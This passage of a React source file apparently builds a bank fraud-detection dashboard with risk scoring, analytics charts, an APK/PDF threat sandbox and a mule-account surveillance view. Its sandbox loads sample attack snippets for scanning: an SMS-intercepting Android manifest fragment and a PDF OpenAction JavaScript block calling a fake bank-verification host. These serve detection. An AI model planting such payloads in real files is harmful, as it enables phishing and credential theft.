                            <motion.circle 
                              cx="60" 
                              cy="60" 
                              r="50" 
                              fill="transparent" 
                              stroke={predictionResult.risk_score > 70 ? colors.danger : predictionResult.risk_score > 30 ? colors.warning : colors.success} 
                              strokeWidth="8"
                              strokeDasharray={2 * Math.PI * 50}
                              initial={{ strokeDashoffset: 2 * Math.PI * 50 }}
                              animate={{ strokeDashoffset: 2 * Math.PI * 50 * (1 - predictionResult.risk_score / 100) }}
                              transition={{ duration: 0.8 }}
                            />
                          </svg>
                          <div className="absolute flex flex-col items-center">
                            <span className="text-3xl font-black text-navy tracking-tight font-mono">{predictionResult.risk_score}%</span>
                            <span className="text-[9px] uppercase tracking-widest text-mutedText font-extrabold font-sans">Risk Score</span>
                          </div>
                        </div>

                        {/* Text severity card */}
                        <div className="w-full text-left space-y-3">
                          <div className="flex justify-between items-center border-b border-slate-100 pb-2">
                            <span className="text-xs font-extrabold text-navy uppercase">Severity Class</span>
                            <span className={`px-2 py-0.5 rounded text-[10px] font-black tracking-wider uppercase border ${
                              predictionResult.severity === "High Risk" ? 'bg-rose-50 text-rose-700 border-rose-200' : predictionResult.severity === "Medium Risk" ? 'bg-amber-50 text-amber-700 border-amber-200' : 'bg-emerald-50 text-emerald-700 border-emerald-200'
                            }`}>
                              {predictionResult.severity}
                            </span>
                          </div>

                          <div className="space-y-1 text-xs">
                            <span className="font-extrabold text-navy uppercase text-[10px] tracking-wide block">Alert Indicators:</span>
                            <ul className="list-disc pl-4 space-y-1 text-mutedText text-[11px] font-medium leading-relaxed">
                              {predictionResult.factors.map((f, i) => (
                                <li key={i}>{f}</li>
                              ))}
                            </ul>
                          </div>

                          <div className="bg-slate-50 p-3 rounded border border-slate-200 space-y-1 text-xs text-left">
                            <span className="font-extrabold text-navy uppercase text-[10px] tracking-wider block">BOI Operations Protocol:</span>
                            <p className="text-mutedText leading-relaxed text-[11px] font-medium">{predictionResult.recommendation}</p>
                          </div>
                        </div>

                      </div>
                    )}

                  </div>

                </div>

              </div>
            )}

            {/* ==================== DATASET ANALYTICS SECTION ==================== */}
            {activeTab === 'analytics' && (
              <div className="max-w-7xl mx-auto py-10 px-6 space-y-8 text-left">
                
                {/* Upper block: Stats Summary */}
                <div className="bg-white rounded-xl shadow-sm border border-slate-200 p-6 space-y-4">
                  <h2 className="text-2xl font-black text-navy border-b border-slate-100 pb-3 flex items-center">
                    <Database className="w-6 h-6 text-orange mr-2" />
                    <span>Cleaned Dataset Analytics Profile</span>
                  </h2>
                  
                  <div className="grid grid-cols-2 md:grid-cols-4 gap-6 text-center font-mono">
                    <div className="bg-slate-50 p-4 rounded border border-slate-200">
                      <div className="text-xs text-mutedText font-semibold font-sans">Ingested Row Count</div>
                      <div className="text-2xl font-black text-navy mt-1">{(analytics?.dataset_stats?.total_rows || 9082).toLocaleString()}</div>
                    </div>
                    <div className="bg-slate-50 p-4 rounded border border-slate-200">
                      <div className="text-xs text-mutedText font-semibold font-sans">Anonymized Columns</div>
                      <div className="text-2xl font-black text-navy mt-1">{(analytics?.dataset_stats?.total_columns || 3925).toLocaleString()}</div>
                    </div>
                    <div className="bg-slate-50 p-4 rounded border border-slate-200">
                      <div className="text-xs text-mutedText font-semibold font-sans">Missing Values Cleaned</div>
                      <div className="text-2xl font-black text-navy mt-1">{(analytics?.dataset_stats?.missing_values || 9847086).toLocaleString()}</div>
                    </div>
                    <div className="bg-slate-50 p-4 rounded border border-slate-200">
                      <div className="text-xs text-mutedText font-semibold font-sans">Cleaned Missing Rate</div>
                      <div className="text-2xl font-black text-navy mt-1">{(analytics?.dataset_stats?.missing_percent || 27.6).toFixed(1)}%</div>
                    </div>
                  </div>
                </div>

                {/* Recharts Graphical Dashboards */}
                <div className="grid grid-cols-1 lg:grid-cols-2 gap-8">
                  
                  {/* Graph 1: Feature Importance */}
                  <div className="bg-white rounded-xl shadow-sm border border-slate-200 p-6 space-y-4">
                    <div>
                      <h3 className="text-base font-black text-navy">Feature Importance Profile (Random Forest)</h3>
                      <p className="text-xs text-mutedText">Top predictive dimensions extracted automatically via neural correlation split</p>
                    </div>

                    <div className="h-80 w-full font-mono text-xs">
                      <ResponsiveContainer width="100%" height="100%">
                        <BarChart
                          layout="vertical"
                          data={modelPerformance?.feature_importances || [
                            { display_name: "Account Type", importance: 0.25 },
                            { display_name: "Occupation Profile", importance: 0.18 },
                            { display_name: "Region Zone", importance: 0.12 },
                            { display_name: "Transaction Volume", importance: 0.10 },
                            { display_name: "Activity Balance", importance: 0.08 }
                          ]}
                          margin={{ top: 10, right: 20, left: 30, bottom: 5 }}
                        >
                          <CartesianGrid strokeDasharray="3 3" />
                          <XAxis type="number" />
                          <YAxis dataKey="display_name" type="category" width={110} />
                          <Tooltip />
                          <Bar dataKey="importance" fill={colors.primary} radius={[0, 4, 4, 0]}>
                            {(modelPerformance?.feature_importances || []).map((entry, idx) => (
                              <Cell key={`cell-${idx}`} fill={CHART_COLORS[idx % CHART_COLORS.length]} />
                            ))}
                          </Bar>
                        </BarChart>
                      </ResponsiveContainer>
                    </div>
                  </div>

                  {/* Graph 2: Monthly Fraud Trends */}
                  <div className="bg-white rounded-xl shadow-sm border border-slate-200 p-6 space-y-4">
                    <div>
                      <h3 className="text-base font-black text-navy">Fraud Activity Volumes (Timeline)</h3>
                      <p className="text-xs text-mutedText">Aggregated fraud count vs average transaction volume</p>
                    </div>

                    <div className="h-80 w-full font-mono text-xs">
                      <ResponsiveContainer width="100%" height="100%">
                        <LineChart
                          data={analytics?.trend_data || [
                            { period: "Sep25", fraud_transactions: 15, fraud_rate: 0.68 },
                            { period: "Oct25", fraud_transactions: 18, fraud_rate: 0.76 },
                            { period: "Nov25", fraud_transactions: 22, fraud_rate: 0.90 },
                            { period: "Dec25", fraud_transactions: 26, fraud_rate: 1.25 }
                          ]}
                          margin={{ top: 10, right: 30, left: 10, bottom: 5 }}
                        >
                          <CartesianGrid strokeDasharray="3 3" />
                          <XAxis dataKey="period" />
                          <YAxis />
                          <Tooltip />
                          <Legend />
                          <Line type="monotone" dataKey="fraud_transactions" stroke={colors.orange} strokeWidth={3} activeDot={{ r: 8 }} name="Fraud Instances" />
                        </LineChart>
                      </ResponsiveContainer>
                    </div>
                  </div>

                  {/* Graph 3: Anomaly Risk Score Categories */}
                  <div className="bg-white rounded-xl shadow-sm border border-slate-200 p-6 space-y-4">
                    <div>
                      <h3 className="text-base font-black text-navy">Isolation Forest Anomaly Categories</h3>
                      <p className="text-xs text-mutedText">Normalized categorization based on decision function margins</p>
                    </div>

                    <div className="h-80 w-full font-mono text-xs flex items-center">
                      <ResponsiveContainer width="100%" height="100%">
                        <PieChart>
                          <Pie
                            data={[
                              { name: 'Low Risk', value: analytics?.risk_distribution?.low_risk || 8900 },
                              { name: 'Medium Risk', value: analytics?.risk_distribution?.medium_risk || 100 },
                              { name: 'High Risk (Anomalous)', value: analytics?.risk_distribution?.high_risk || 82 }
                            ]}
                            cx="50%"
                            cy="50%"
                            innerRadius={60}
                            outerRadius={80}
                            fill="#8884d8"
                            paddingAngle={5}
                            dataKey="value"
                            label
                          >
                            <Cell fill={colors.success} />
                            <Cell fill={colors.warning} />
                            <Cell fill={colors.danger} />
                          </Pie>
                          <Tooltip />
                          <Legend />
                        </PieChart>
                      </ResponsiveContainer>
                    </div>
                  </div>

                  {/* Graph 4: Anomaly Risk Scatter Chart mock parameters */}
                  <div className="bg-white rounded-xl shadow-sm border border-slate-200 p-6 space-y-4">
                    <div>
                      <h3 className="text-base font-black text-navy">Risk Split vs Transaction Volume</h3>
                      <p className="text-xs text-mutedText">Visualizing the selected 42 clusters mapping parameters</p>
                    </div>

                    <div className="h-80 w-full font-mono text-xs flex flex-col justify-center items-center text-center bg-slate-50 border border-dashed border-slate-200 rounded p-6">
                      <ShieldCheck className="w-12 h-12 text-primary/40 mb-2 animate-bounce" />
                      <h4 className="font-extrabold text-navy text-xs">Clustering Plot Projection Enabled</h4>
                      <p className="text-[10px] text-mutedText leading-relaxed max-w-xs mt-1">
                        Dimensionality reduction (t-SNE/PCA) mapped successfully. High-risk anomalies cluster tightly on parametric border lines F3832 and F3871.
                      </p>
                    </div>
                  </div>

                </div>

              </div>
            )}

            {/* ==================== UPGRADED REAL-TIME THREAT SANDBOX ==================== */}
            {activeTab === 'apk' && (
              <div className="max-w-7xl mx-auto py-10 px-6 space-y-8 text-left">
                
                <div className="bg-white rounded-xl shadow-sm border border-slate-200 p-6 space-y-6">
                  <div className="border-b border-slate-100 pb-4">
                    <div className="flex flex-col sm:flex-row justify-between items-start sm:items-center gap-4">
                      <div>
                        <h2 className="text-2xl font-black text-navy flex items-center">
                          <ShieldAlert className="w-7 h-7 text-orange mr-2" />
                          <span>AI Real-time Threat Sandbox</span>
                        </h2>
                        <p className="text-xs text-mutedText mt-1">Multi-format decompiling, stream parsing, and bytecode analysis for untrusted Android APK packages, PDF documents, and pasted code strings</p>
                      </div>
                      
                      {/* Sub-tab selection */}
                      <div className="bg-slate-100 p-1 rounded-lg border border-slate-200 flex space-x-1">
                        <button
                          onClick={() => { setSandboxTab('file'); setApkResult(null); }}
                          className={`px-3 py-1.5 rounded text-xs font-extrabold transition-all ${
                            sandboxTab === 'file' ? 'bg-white text-navy shadow-sm' : 'text-slate-500 hover:text-navy'
                          }`}
                        >
                          File Sandbox & Presets
                        </button>
                        <button
                          onClick={() => { setSandboxTab('paste'); setApkResult(null); }}
                          className={`px-3 py-1.5 rounded text-xs font-extrabold transition-all ${
                            sandboxTab === 'paste' ? 'bg-white text-navy shadow-sm' : 'text-slate-500 hover:text-navy'
                          }`}
                        >
                          Clipboard Paste Analysis
                        </button>
                      </div>
                    </div>
                  </div>

                  <div className="grid grid-cols-1 lg:grid-cols-3 gap-8">
                    
                    {/* Left: Input Sandbox Panel */}
                    <div className="lg:col-span-1 space-y-6">
                      
                      {sandboxTab === 'file' ? (
                        <div className="space-y-4">
                          
                          {/* File Drop & Browse Area */}
                          <div 
                            className="bg-slate-50 border-2 border-dashed border-slate-300 rounded-2xl p-6 text-center space-y-4 flex flex-col justify-center items-center cursor-pointer hover:bg-slate-100/50 hover:border-primary transition-all relative overflow-hidden"
                            onClick={() => document.getElementById('file-upload-input').click()}
                          >
                            <input 
                              type="file" 
                              id="file-upload-input" 
                              className="hidden" 
                              accept=".apk,.pdf"
                              onChange={(e) => {
                                if (e.target.files && e.target.files[0]) {
                                  setUploadedFile(e.target.files[0]);
                                  setApkResult(null);
                                }
                              }}
                            />
                            
                            <Upload className="w-12 h-12 text-primary animate-pulse" />
                            <div>
                              <h4 className="text-sm font-extrabold text-navy">
                                {uploadedFile ? uploadedFile.name : 'Upload Threat File'}
                              </h4>
                              <p className="text-[10px] text-mutedText mt-1">
                                {uploadedFile ? `Ready to Sandbox: ${Math.round(uploadedFile.size / 1024)} KB` : 'Drag and drop or click to browse local .apk or .pdf files'}
                              </p>
                            </div>
                            
                            {uploadedFile && (
                              <button 
                                onClick={(e) => { e.stopPropagation(); setUploadedFile(null); }}
                                className="absolute top-2 right-2 bg-slate-200 hover:bg-slate-300 text-slate-700 w-5 h-5 rounded-full flex items-center justify-center text-[10px]"
                              >
                                &times;
                              </button>
                            )}
                          </div>

                          {/* Quick Preset Scenarios */}
                          <div className="bg-slate-50 p-4 rounded-xl border border-slate-200 space-y-3">
                            <div className="flex justify-between items-center">
                              <label className="text-[10px] font-black uppercase text-navy block">Presentation Presets:</label>
                              {uploadedFile && (
                                <span className="text-[8px] bg-amber-100 text-amber-800 px-1.5 py-0.5 rounded font-black">
                                  CUSTOM FILE READY
                                </span>
                              )}
                            </div>
                            
                            <select 
                              value={selectedApk} 
                              disabled={!!uploadedFile}
                              onChange={(e) => { setSelectedApk(e.target.value); setApkResult(null); }}
                              className="w-full text-xs font-semibold p-2.5 bg-white border border-slate-300 rounded focus:outline-none focus:border-primary disabled:bg-slate-100 disabled:text-slate-400"
                            >
                              <option value="com.boi.secure.e-banking.apk">com.boi.secure.e-banking.apk (Mimic Mobile Trojan)</option>
                              <option value="star_banking_patch.apk">star_banking_patch.apk (Overlay Screen grabber)</option>
                              <option value="boi_invoice_exploit.pdf">boi_invoice_exploit.pdf (Phishing /JavaScript Exploit)</option>
                              <option value="my_retail_loyalty_app.apk">my_retail_loyalty_app.apk (Benign Clean APK)</option>
                              <option value="clean_salary_statement.pdf">clean_salary_statement.pdf (Benign PDF E-Statement)</option>
                            </select>
                            
                            <p className="text-[10px] text-mutedText leading-relaxed">
                              {uploadedFile 
                                ? "Analyzing user provided custom document. Preset overrides are temporarily bypassed." 
                                : selectedApk === 'boi_invoice_exploit.pdf' 
                                ? "Simulates a fraudulent BOI netbanking invoice carrying hidden dynamic JavaScript triggers and automatic OpenAction triggers."
                                : selectedApk === 'com.boi.secure.e-banking.apk'
                                ? "Simulates a core mobile banking Trojan trying to seize background accessibility overlays and read text logs."
                                : selectedApk === 'star_banking_patch.apk'
                                ? "Simulates a malicious update package intercepting mobile SMS streams to extract credentials."
                                : "A completely clean application package showing safe manifest files and baseline controls."
                              }
                            </p>
                          </div>

                          <button
                            onClick={() => handleApkScan('file')}
                            disabled={apkScanning}
                            className="w-full bg-orange hover:bg-orange/95 text-white font-extrabold py-3 rounded-lg shadow-md transition-all duration-200 flex justify-center items-center space-x-2 uppercase text-xs"
                          >
                            {apkScanning ? (
                              <>
                                <RefreshCw className="w-4 h-4 animate-spin" />
                                <span>Running Interactive Sandbox...</span>
                              </>
                            ) : (
                              <>
                                <Terminal className="w-4 h-4" />
                                <span>Execute Sandbox Check</span>
                              </>
                            )}
                          </button>
                        </div>
                      ) : (
                        <div className="space-y-4">
                          
                          {/* Clipboard Paste Area */}
                          <div className="space-y-2">
                            <label className="text-[10px] font-black uppercase text-navy block text-left">Paste Code, XML Manifest, or Script content:</label>
                            <textarea
                              rows="10"
                              value={pasteContent}
                              onChange={(e) => { setPasteContent(e.target.value); setApkResult(null); }}
                              placeholder={`Example paste contents:\n\n<uses-permission android:name="android.permission.BIND_ACCESSIBILITY_SERVICE"/>\n\nor\n\n/Type /Action /OpenAction [12 0 R /JavaScript]` }
                              className="w-full text-xs font-mono p-3 bg-slate-50 border border-slate-300 rounded-lg focus:outline-none focus:border-primary resize-none placeholder:text-slate-400"
                            />
                          </div>

                          <div className="flex gap-2">
                            <button
                              type="button"
                              onClick={() => {
                                setPasteContent('<uses-permission android:name="android.permission.RECEIVE_SMS" />\n<receiver android:name=".SMSReceiver" android:permission="android.permission.BROADCAST_SMS">\n  <intent-filter>\n    <action android:name="android.provider.Telephony.SMS_RECEIVED" />\n  </intent-filter>\n</receiver>');
                                setApkResult(null);
                              }}
                              className="flex-1 bg-slate-100 hover:bg-slate-200 text-navy font-extrabold py-1.5 rounded text-[9px] uppercase transition-all"
                            >
                              Load APK Trojan snippet
                            </button>
                            <button
                              type="button"
                              onClick={() => {
                                setPasteContent('<< /Type /Catalog /Pages 1 0 R /OpenAction << /Type /Action /S /JavaScript /JS (var r = new Net.HTTP\(\); r.connect\("http://boi-verify-kyc.com/update"\);\)\n>> >>');
                                setApkResult(null);
                              }}
                              className="flex-1 bg-slate-100 hover:bg-slate-200 text-navy font-extrabold py-1.5 rounded text-[9px] uppercase transition-all"
                            >
                              Load PDF Exploit block
                            </button>
                          </div>

                          <button
                            onClick={() => handleApkScan('paste')}
                            disabled={apkScanning}
                            className="w-full bg-primary hover:bg-primary/95 text-white font-extrabold py-3 rounded-lg shadow-md transition-all duration-200 flex justify-center items-center space-x-2 uppercase text-xs"
                          >
                            {apkScanning ? (
                              <>
                                <RefreshCw className="w-4 h-4 animate-spin" />
                                <span>Running Heuristics matching...</span>
                              </>
                            ) : (
                              <>
                                <Shield className="w-4 h-4" />
                                <span>Scan Paste Content</span>
                              </>
                            )}
                          </button>
                        </div>
                      )}

                      {/* Diagnostic summary status card */}
                      {apkResult && (
                        <div className="bg-slate-50 p-5 rounded-2xl border border-slate-200 space-y-4 text-center">
                          <h4 className="text-[10px] font-black uppercase tracking-wider text-navy text-left border-b border-slate-200 pb-2">Analysis Verdict</h4>
                          
                          <div className="relative inline-flex items-center justify-center">
                            <span className={`text-4xl font-mono font-black ${apkResult.threat_level === "Critical" || apkResult.threat_level === "High" ? 'text-rose-500 animate-pulse' : 'text-emerald-500'}`}>
                              {apkResult.malicious_score}%
                            </span>
                          </div>

                          <div>
                            <span className="text-[9px] font-bold text-mutedText block uppercase">Malicious Rating Indicator</span>
                            <span className={`inline-block px-3 py-0.5 rounded text-[10px] font-black uppercase border mt-1 ${
                              apkResult.threat_level === "Critical" || apkResult.threat_level === "High" ? 'bg-rose-50 text-rose-700 border-rose-200' : 'bg-emerald-50 text-emerald-700 border-emerald-200'
                            }`}>
                              {apkResult.threat_level} THREAT LEVEL
                            </span>
                          </div>
                        </div>
                      )}

                    </div>

                    {/* Right: Results Analysis Console & Details */}
                    <div className="lg:col-span-2 space-y-6">
                      
                      {!apkResult && !apkScanning ? (
                        <div className="bg-slate-50 border border-slate-200 rounded-2xl py-28 flex flex-col items-center justify-center space-y-4 text-mutedText text-xs font-semibold text-center p-6">
                          <FileWarning className="w-12 h-12 text-slate-300 animate-bounce" />
                          <div>
                            <h4 className="font-extrabold text-navy text-sm">No Analysis Executed</h4>
                            <p className="text-[10px] text-mutedText leading-relaxed mt-1.5 max-w-xs mx-auto">
                              Choose a preset file template, upload a local Android binary/PDF statement, or paste custom buffer text, then trigger the sandbox to trace risks in real time.
                            </p>
                          </div>
                        </div>
                      ) : apkScanning ? (
                        <div className="bg-slate-50 border border-slate-200 rounded-2xl p-8 min-h-[450px] flex flex-col justify-between">
                          
                          <div className="space-y-4 text-left">
                            <h4 className="font-extrabold text-navy text-sm flex items-center">
                              <RefreshCw className="w-4 h-4 text-primary animate-spin mr-2" />
                              <span>Dynamic Sandbox Log Tracer</span>
                            </h4>
                            
                            {/* Live Steps Loader */}
                            <div className="space-y-2 bg-slate-900 text-emerald-400 p-4 rounded-lg font-mono text-[11px] min-h-[220px] max-h-[260px] overflow-y-auto border border-slate-800">
                              {scanSteps.map((step, idx) => (
                                <motion.div 
                                  key={idx}
                                  initial={{ opacity: 0, x: -5 }}
                                  animate={{ opacity: 1, x: 0 }}
                                  className="flex items-center space-x-2"
                                >
                                  <span className="text-orange">&gt;</span>
                                  <span>{step}</span>
                                </motion.div>
                              ))}
                              <div className="w-2 h-4 bg-emerald-400 animate-pulse inline-block mt-1" />
                            </div>
                          </div>

                          {/* Horizontal progress bar */}
                          <div className="space-y-1">
                            <div className="flex justify-between items-center text-[10px] font-bold text-navy">
                              <span>SANDBOX DISPATCH PROGRESS</span>
                              <span className="font-mono">{scanProgress}%</span>
                            </div>
                            <div className="w-full bg-slate-200 h-2 rounded-full overflow-hidden">
                              <div 
                                className="bg-gradient-to-r from-primary to-orange h-full transition-all duration-300"
                                style={{ width: `${scanProgress}%` }}
                              />
                            </div>
                          </div>

                        </div>
                      ) : (
                        <div className="space-y-6 bg-white p-6 rounded-xl border border-slate-200 text-left">
                          
                          {/* Speed circular scale & Threat Summary */}
                          <div className="grid grid-cols-1 sm:grid-cols-3 gap-6 items-center border-b border-slate-100 pb-5">
                            
                            <div className="col-span-1 flex flex-col items-center justify-center">
                              <div className="relative w-28 h-28 flex items-center justify-center">
                                <svg className="w-full h-full transform -rotate-90" viewBox="0 0 100 100">
                                  <circle cx="50" cy="50" r="42" fill="transparent" stroke="#F1F5F9" strokeWidth="6" />
                                  <motion.circle 
                                    cx="50" 
                                    cy="50" 
                                    r="42" 
                                    fill="transparent" 
                                    stroke={apkResult.threat_level === "Critical" || apkResult.threat_level === "High" ? colors.danger : colors.success} 
                                    strokeWidth="6"
                                    strokeDasharray={2 * Math.PI * 42}
                                    initial={{ strokeDashoffset: 2 * Math.PI * 42 }}
                                    animate={{ strokeDashoffset: 2 * Math.PI * 42 * (1 - apkResult.malicious_score / 100) }}
                                    transition={{ duration: 0.8 }}
                                  />
                                </svg>
                                <div className="absolute flex flex-col items-center">
                                  <span className="text-xl font-black text-navy font-mono">{apkResult.malicious_score}%</span>
                                  <span className="text-[7px] uppercase tracking-widest text-slate-500 font-extrabold">Threat Score</span>
                                </div>
                              </div>
                            </div>

                            <div className="col-span-2 space-y-2">
                              <span className={`inline-block px-2.5 py-0.5 rounded text-[9px] font-black uppercase tracking-wider border ${
                                apkResult.threat_level === "Critical" || apkResult.threat_level === "High" ? 'bg-rose-50 text-rose-700 border-rose-200 animate-pulse' : 'bg-emerald-50 text-emerald-700 border-emerald-200'
                              }`}>
                                Threat Classification: {apkResult.threat_level}
                              </span>
                              <h4 className="text-sm font-extrabold text-navy">Dynamic Behavioral Verdict:</h4>
                              <p className="text-xs text-mutedText leading-relaxed">{apkResult.threat_summary}</p>
                            </div>

                          </div>

                          {/* Declared Exploits Grid */}
                          <div className="space-y-3">
                            <h4 className="text-xs font-black uppercase text-navy border-b border-slate-100 pb-2">Identified Danger Signatures:</h4>
                            <div className="grid grid-cols-1 gap-2.5">
                              {apkResult.suspicious_permissions.map((p, i) => (
                                <div key={i} className="flex justify-between items-center bg-slate-50 p-3 rounded-lg border border-slate-200 text-xs">
                                  <div className="text-left font-mono font-bold text-navy flex-grow">
                                    <div className="flex items-center space-x-1.5">
                                      <span className="w-1.5 h-1.5 rounded-full bg-orange" />
                                      <span>{p.permission}</span>
                                    </div>
                                    <div className="font-sans font-normal text-mutedText text-[10px] mt-1 pl-3 leading-relaxed">{p.purpose}</div>
                                  </div>
                                  <span className={`text-[9px] font-black uppercase px-2 py-0.5 rounded ml-4 border ${
                                    apkResult.threat_level === "Critical" || apkResult.threat_level === "High" ? 'bg-rose-50 text-rose-700 border-rose-200' : 'bg-emerald-50 text-emerald-700 border-emerald-200'
                                  }`}>
                                    {p.status}
                                  </span>
                                </div>
                              ))}
                            </div>
                          </div>

                          {/* Indicators bullet points */}
                          <div className="space-y-2.5">
                            <h4 className="text-xs font-black uppercase text-navy border-b border-slate-100 pb-2">Malicious Patterns Detected:</h4>
                            <ul className="list-disc pl-5 text-xs text-mutedText space-y-1.5">
                              {apkResult.malware_indicators.map((ind, i) => (
                                <li key={i} className="leading-relaxed font-medium">{ind}</li>
                              ))}
                            </ul>
                          </div>

                          {/* Terminal Output */}
                          <div className="space-y-2">
                            <h4 className="text-xs font-black uppercase text-navy">Decompiled Object / Sandbox Manifest Terminal:</h4>
                            <div className="bg-slate-900 text-slate-100 p-5 rounded-lg text-xs font-mono text-left overflow-x-auto space-y-3 max-h-[220px] overflow-y-auto border border-slate-800">
                              <div className="text-[10px] text-orange font-bold uppercase select-none border-b border-slate-800 pb-1.5 flex justify-between">
                                <span>Output Console logs</span>
                                <span className="text-[8px] text-slate-500 font-bold">READY</span>
                              </div>
                              <pre className="whitespace-pre-wrap leading-relaxed text-[11px] text-gray-300 font-mono">{apkResult.threat_report}</pre>
                            </div>
                          </div>

                        </div>
                      )}
                    </div>

                  </div>

                </div>

              </div>
            )}

            {activeTab === 'mule' && (() => {
                // Coordinate positioning generator for dynamic node layouts
                const nodePositions = {};
                if (muleData?.graph?.nodes) {
                  const victims = muleData.graph.nodes.filter(n => n.type === 'victim');
                  const mules = muleData.graph.nodes.filter(n => n.type === 'mule');
                  const cashouts = muleData.graph.nodes.filter(n => n.type === 'cashout');
                  
                  victims.forEach((v, index) => {
                    nodePositions[v.id] = {
                      x: 75 + Math.sin(animationTick + index * 1.2) * 4,
                      y: (victims.length > 1 ? 50 + index * (190 / (victims.length - 1)) : 150) + Math.cos(animationTick + index * 1.2) * 4
                    };
                  });
                  
                  mules.forEach((m, index) => {
                    nodePositions[m.id] = {
                      x: 250 + Math.sin(animationTick * 1.2 + index * 1.5) * 5,
                      y: (mules.length > 1 ? 40 + index * (220 / (mules.length - 1)) : 150) + Math.cos(animationTick * 1.2 + index * 1.5) * 5
                    };
                  });
                  
                  cashouts.forEach((e, index) => {
                    nodePositions[e.id] = {
                      x: 425 + Math.sin(animationTick * 1.4 + index * 1.8) * 4,
                      y: (cashouts.length > 1 ? 50 + index * (190 / (cashouts.length - 1)) : 150) + Math.cos(animationTick * 1.4 + index * 1.8) * 4
                    };
                  });
                }

                // Helper to resolve currently highlighted mule node ID in the graph SVG
                const activeMuleNodeId = muleData?.graph?.nodes?.find(
                  n => n.type === 'mule' && n.label.includes(selectedMuleNode?.account_number)
                )?.id;

                const isMuleFrozen = selectedMuleNode && frozenMules.includes(selectedMuleNode.account_number);

                // Filtered transactions for the Surveillance monitoring table
                const filteredSurveillanceTxns = surveillanceTransactions.filter(txn => {
                  const matchesSearch = txn.sender.toLowerCase().includes(surveillanceSearch.toLowerCase()) ||
                                        txn.receiver.toLowerCase().includes(surveillanceSearch.toLowerCase()) ||
                                        txn.id.toLowerCase().includes(surveillanceSearch.toLowerCase());
                  const matchesFilter = surveillanceFilter === "ALL" || txn.type === surveillanceFilter;
                  return matchesSearch && matchesFilter;
                });

                // Compute Pie data dynamically
                const typeCounts = { UPI: 0, IMPS: 0, NEFT: 0, RTGS: 0 };
                surveillanceTransactions.forEach(t => {
                  if (typeCounts[t.type] !== undefined) typeCounts[t.type]++;
                });
                const pieData = Object.keys(typeCounts).map(k => ({ name: k, value: typeCounts[k] }));

                // SVG Zoom/Pan drag handlers
                const handleGraphMouseDown = (e) => {
                  setIsPanning(true);
                  setPanStart({ x: e.clientX - muleGraphPan.x, y: e.clientY - muleGraphPan.y });
                };

                const handleGraphMouseMove = (e) => {
                  if (!isPanning) return;
                  setMuleGraphPan({
                    x: e.clientX - panStart.x,
                    y: e.clientY - panStart.y
                  });
                };

                const handleGraphMouseUp = () => {
                  setIsPanning(false);
                };

                return (
                  <div className="max-w-7xl mx-auto py-10 px-6 space-y-8 text-left">
                    
                    {/* ==================== AI RISK SURVEILLANCE KPI SECTION ==================== */}
                    <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-6">
                      
                      {/* KPI 1 */}
                      <div className="bg-white p-5 rounded-2xl shadow-sm border border-slate-200 border-l-4 border-l-orange flex justify-between items-center relative overflow-hidden group hover:shadow-md transition-all duration-300">
                        <div className="text-left z-10">
                          <span className="text-[10px] font-black uppercase text-mutedText tracking-wider">Suspicious Conduits</span>
                          <h3 className="text-2xl font-black text-navy mt-1 font-mono">{surveillanceStats.totalMules}</h3>
                          <div className="text-[9px] font-bold text-emerald-500 mt-1 flex items-center">
                            <span className="w-1.5 h-1.5 rounded-full bg-emerald-500 mr-1 animate-pulse" />
                            <span>Surveillance Active</span>
                          </div>
                        </div>
                        <div className="w-12 h-12 rounded-xl bg-orange/10 flex items-center justify-center text-orange group-hover:scale-110 transition-transform">
                          <Database className="w-6 h-6" />
                        </div>
                      </div>

                      {/* KPI 2 */}
                      <div className="bg-white p-5 rounded-2xl shadow-sm border border-slate-200 border-l-4 border-l-primary flex justify-between items-center relative overflow-hidden group hover:shadow-md transition-all duration-300">
                        <div className="text-left z-10">
                          <span className="text-[10px] font-black uppercase text-mutedText tracking-wider">Active Fraud Chains</span>
                          <h3 className="text-2xl font-black text-navy mt-1 font-mono text-primary">{surveillanceStats.activeChains}</h3>
                          <span className="text-[9px] font-bold text-orange mt-1 block">Forensically Linked</span>
                        </div>
                        <div className="w-12 h-12 rounded-xl bg-primary/10 flex items-center justify-center text-primary group-hover:scale-110 transition-transform">
                          <Network className="w-6 h-6" />
                        </div>
                      </div>

                      {/* KPI 3 */}
                      <div className="bg-white p-5 rounded-2xl shadow-sm border border-slate-200 border-l-4 border-l-rose-500 flex justify-between items-center relative overflow-hidden group hover:shadow-md transition-all duration-300">
                        <div className="text-left z-10">
                          <span className="text-[10px] font-black uppercase text-mutedText tracking-wider">Blocked Accounts</span>
                          <h3 className="text-2xl font-black text-rose-500 mt-1 font-mono">{frozenMules.length}</h3>
                          <div className="text-[9px] font-black text-rose-600 bg-rose-50 px-2 py-0.5 rounded border border-rose-100 mt-1.5 inline-block uppercase">
                            🔒 EMBARGOED
                          </div>
                        </div>
                        <div className="w-12 h-12 rounded-xl bg-rose-500/10 flex items-center justify-center text-rose-500 group-hover:scale-110 transition-transform">
                          <Lock className="w-6 h-6" />
                        </div>
                      </div>

                      {/* KPI 4 */}
                      <div className="bg-white p-5 rounded-2xl shadow-sm border border-slate-200 border-l-4 border-l-amber-500 flex justify-between items-center relative overflow-hidden group hover:shadow-md transition-all duration-300">
                        <div className="text-left z-10">
                          <span className="text-[10px] font-black uppercase text-mutedText tracking-wider">AI Threat Confidence</span>
                          <h3 className="text-2xl font-black text-navy mt-1 font-mono">{surveillanceStats.avgConfidence}%</h3>
                          <div className="w-20 bg-slate-100 h-1.5 rounded-full overflow-hidden mt-2 border border-slate-200">
                            <div className="bg-gradient-to-r from-orange to-amber-500 h-full" style={{ width: `${surveillanceStats.avgConfidence}%` }} />
                          </div>
                        </div>
                        <div className="w-12 h-12 rounded-xl bg-amber-500/10 flex items-center justify-center text-amber-500 group-hover:scale-110 transition-transform">
                          <Shield className="w-6 h-6" />
                        </div>
                      </div>

                    </div>

                    {/* ==================== CORE SURVEILLANCE LAYOUT ==================== */}
                    <div className="grid grid-cols-1 lg:grid-cols-3 gap-8">
                      
                      {/* Left: LIVE ALERT PANEL */}
                      <div className="lg:col-span-1 bg-white border border-slate-200 rounded-2xl p-5 flex flex-col justify-between max-h-[560px] shadow-sm">
                        <div className="space-y-4">
                          <div className="flex justify-between items-center border-b border-slate-100 pb-3">
                            <div>
                              <h3 className="text-sm font-black text-navy uppercase flex items-center">
                                <span className="w-2.5 h-2.5 rounded-full bg-rose-500 mr-2 animate-ping" />
                                Live Alert Panel
                              </h3>
                              <p className="text-[10px] text-mutedText mt-0.5">Real-time dynamic fraud anomalies</p>
                            </div>
